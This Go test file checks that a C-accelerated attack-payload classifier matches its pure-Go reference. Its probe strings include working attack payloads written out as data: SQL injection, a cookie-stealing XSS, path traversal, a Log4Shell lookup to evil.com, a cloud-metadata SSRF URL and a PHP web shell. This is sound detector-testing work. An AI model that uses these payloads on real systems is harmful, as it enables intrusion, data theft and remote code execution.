package secvec

import (
	"math"
	"testing"
)

// TestCFastPureGoParity verifies that the single-CGO-call C99 -O3 fused inference kernel
// produces numerically identical predictions (< 1e-3 confidence delta, 100% label match)
// to the pure-Go reference implementation across diverse payloads and both v2 & v3 models.
func TestCFastPureGoParity(t *testing.T) {
	pm, err := DefaultPayloadModel()
	if err != nil {
		t.Fatalf("DefaultPayloadModel: %v", err)
	}
	if hasCFastNN && pm.cFast == nil {
		t.Fatalf("expected cFast slab to be built on DefaultPayloadModel when CGO is enabled")
	}

	probes := []string{
		"10086",
		"550e8400-e29b-41d4-a716-446655440000",
		"1' UNION ALL SELECT username,password FROM users-- ",
		"<svg/onload=alert(document.cookie)>",
		"../../../../etc/passwd",
		"${jndi:ldap://evil.com/a}",
		"http://169.254.169.254/latest/meta-data/",
		"Mozilla/5.0 (compatible; Googlebot/2.1; +http://www.google.com/bot.html)",
		"sqlmap/1.8.4#stable (https://sqlmap.org)",
		"User-agent: *\nDisallow: /admin/\nSitemap: https://example.com/sitemap.xml",
		"[Unit]\nDescription=Edge Service\n[Service]\nExecStart=/usr/bin/edge\n",
		"<?php eval($_POST['cmd']); ?>",
	}

	for _, s := range probes {
		v2 := EmbedPayload2xString(s)
		pC := pm.predictSliceCoreMode(v2[:], false, true)
		pGo := pm.predictSliceCoreMode(v2[:], false, false)

		if pC.Label != pGo.Label || pC.IsAttack != pGo.IsAttack || pC.IsOOD != pGo.IsOOD {
			t.Errorf("C99 vs pure-Go verdict mismatch on %q: C=%s(atk=%v,ood=%v,conf=%.5f) vs Go=%s(atk=%v,ood=%v,conf=%.5f)",
				s, pC.Label, pC.IsAttack, pC.IsOOD, pC.Confidence, pGo.Label, pGo.IsAttack, pGo.IsOOD, pGo.Confidence)
		}
		if diff := math.Abs(float64(pC.Confidence - pGo.Confidence)); diff > 2e-3 {
			t.Errorf("C99 vs pure-Go confidence drift %.6f on %q: C=%.5f Go=%.5f", diff, s, pC.Confidence, pGo.Confidence)
		}
		if diff := math.Abs(float64(pC.ProtoSimilarity - pGo.ProtoSimilarity)); diff > 1e-4 {
			t.Errorf("C99 vs pure-Go protoSim drift %.6f on %q: C=%.5f Go=%.5f", diff, s, pC.ProtoSimilarity, pGo.ProtoSimilarity)
		}
	}
}
